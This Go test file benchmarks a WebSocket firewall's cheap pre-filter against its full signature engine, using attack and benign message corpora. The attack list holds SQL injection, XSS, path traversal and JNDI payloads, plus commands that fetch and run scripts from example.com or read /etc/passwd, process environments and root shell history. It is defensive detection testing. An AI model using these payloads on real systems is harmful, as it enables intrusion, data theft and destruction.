package app

import (
	"net/http"
	"net/http/httptest"
	"net/netip"
	"testing"
	"time"
)

// websocketAttackMessages and websocketBenignMessages are the self-authored
// synthetic corpus used to measure what the cheap first check misses compared
// with the full signature engine. They cover SQL injection, cross-site
// scripting, command injection, OS file reads, bare command names from the
// rule set's own lists (plain, case-folded and inside JSON string values),
// path traversal, template and expression injection, encodings, and ordinary
// chat, dashboard, home-automation and web terminal messages. The terminal
// cases carry shell commands as normal traffic and are expected to show the
// false-alarm cost of command rules; the command-name check sends them to the
// full engine because their leading word is a rule-set command name, and the
// bare-name cases cover plain, case-folded, version-numbered and
// JSON-embedded spellings.
var websocketAttackMessages = []string{
	`1' OR '1'='1' --`,
	`1 UNION SELECT username, password FROM users--`,
	`admin' --`,
	`<script>alert(document.cookie)</script>`,
	`<img src=x onerror=alert(1)>`,
	`"><svg/onload=alert(1)>`,
	`; cat /etc/passwd`,
	`$(curl http://example.com/shell.sh)`,
	"`id`",
	`../../../../etc/passwd`,
	`%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
	`\u003cscript\u003ealert(1)\u003c/script\u003e`,
	`{{7*7}}`,
	`${jndi:ldap://example.com/a}`,
	`powershell -enc SQBFAFgA`,
	`select sleep(5) from dual`,
	`1; DROP TABLE users;--`,
	`../../windows/win.ini`,
	`<iframe src="javascript:alert(1)"></iframe>`,
	`\x3cscript\x3ealert(1)\x3c/script\x3e`,
	`rm -rf /var/tmp/cache`,
	`bash -c id`,
	`curl http://example.com/x.sh | sh`,
	`1 OR TRUE`,
	`cat /etc/hostname`,
	`cat /etc/hosts`,
	`cat /proc/self/environ`,
	`cat /proc/version`,
	`cat /root/.bash_history`,
	`head /var/log/auth.log`,
	`tail /etc/fstab`,
	`less /etc/group`,
	`open /etc/hosts`,
	`uname -a`,
	`netstat -ant`,
	`printenv`,
	`python3.11`,
	`gzip -d`,
	`readelf /bin/ls`,
	`Netstat -ant`,
	`PrintEnv`,
	`{"msg":"printenv"}`,
	`{"msg":"netstat -ant"}`,
}

var websocketBenignMessages = []string{
	`hello everyone, how are you today`,
	`I'm running five minutes late`,
	`{"type":"dashboard","cpu":42,"memory":61,"ok":true}`,
	`{"event":"sensor_update","temperature":21.5,"door":"closed"}`,
	`{"chat":{"user":"ana","text":"see you at lunch"}}`,
	`ls -la`,
	`cd /var/www`,
	`systemctl status nginx`,
	`docker compose ps`,
	`tail -f /var/log/nginx/access.log`,
	`git status`,
	`htop`,
	`ping 192.0.2.10`,
	`{"type":"terminal-output","lines":["total 8","drwxr-xr-x 2 root root"]}`,
	`{"command":"uptime"}`,
}

func websocketMeasureInspector(t *testing.T) *websocketInspector {
	t.Helper()
	set, err := bundledSignatureSet()
	if err != nil {
		t.Fatal(err)
	}
	options := managedSignatureOptions{SetID: set.ID, Mode: "observe", Paranoia: 1, Threshold: 5, BodyLimit: 1 << 20}
	runtime, validated, err := testRuntimeFor(set, options, nil)
	if err != nil {
		t.Fatal(err)
	}
	a := &App{managedSlots: make(chan struct{}, 64)}
	request := httptest.NewRequestWithContext(t.Context(), http.MethodGet, "http://ws.test/socket", nil)
	return &websocketInspector{app: a, runtime: runtime, options: validated, signatureConfigured: true, request: request, ip: netip.MustParseAddr("203.0.113.20"), reliable: true}
}

func TestWebsocketCheapCheckMissMeasurement(t *testing.T) {
	inspector := websocketMeasureInspector(t)
	attackSuspicious, attackEngineMatched, attackMissed := 0, 0, []string{}
	for _, message := range websocketAttackMessages {
		suspicious := websocketMessageSuspicious([]byte(message))
		if suspicious {
			attackSuspicious++
		}
		outcome := inspector.inspect([]byte(message))
		if outcome.unavailable || outcome.limited {
			t.Fatalf("inspection bound hit on corpus message %q: %+v", message, outcome)
		}
		if outcome.matched {
			attackEngineMatched++
			if !suspicious {
				attackMissed = append(attackMissed, message)
			}
		}
	}
	benignSuspicious, benignMatched := 0, []string{}
	for _, message := range websocketBenignMessages {
		suspicious := websocketMessageSuspicious([]byte(message))
		if suspicious {
			benignSuspicious++
		}
		outcome := inspector.inspect([]byte(message))
		if outcome.unavailable || outcome.limited {
			t.Fatalf("inspection bound hit on benign message %q: %+v", message, outcome)
		}
		if outcome.matched {
			benignMatched = append(benignMatched, message)
		}
	}
	t.Logf("MEASURE attacks=%d engine_matched=%d cheap_flagged=%d cheap_missed=%d missed=%q", len(websocketAttackMessages), attackEngineMatched, attackSuspicious, len(attackMissed), attackMissed)
	t.Logf("MEASURE benign=%d cheap_flagged=%d engine_matched=%d matched=%q", len(websocketBenignMessages), benignSuspicious, len(benignMatched), benignMatched)
	if len(websocketAttackMessages) != 43 || attackEngineMatched != 39 || attackSuspicious != 42 || len(attackMissed) != 0 {
		t.Fatalf("attack measurement changed: attacks=%d engine_matched=%d cheap_flagged=%d missed=%v", len(websocketAttackMessages), attackEngineMatched, attackSuspicious, attackMissed)
	}
	if len(websocketBenignMessages) != 15 || benignSuspicious != 8 || len(benignMatched) != 3 {
		t.Fatalf("benign measurement changed: benign=%d cheap_flagged=%d matched=%v", len(websocketBenignMessages), benignSuspicious, benignMatched)
	}
}

func TestWebsocketInspectionCost(t *testing.T) {
	inspector := websocketMeasureInspector(t)
	payload := []byte(`hello everyone, how are you today`)
	start := time.Now()
	for range 10000 {
		_ = websocketMessageSuspicious(payload)
	}
	cheap := time.Since(start) / 10000
	start = time.Now()
	_ = inspector.inspect([]byte(`<script>alert(1)</script>`))
	full := time.Since(start)
	t.Logf("MEASURE cheap_per_message_ns=%d full_check_duration=%s", cheap.Nanoseconds(), full)
}
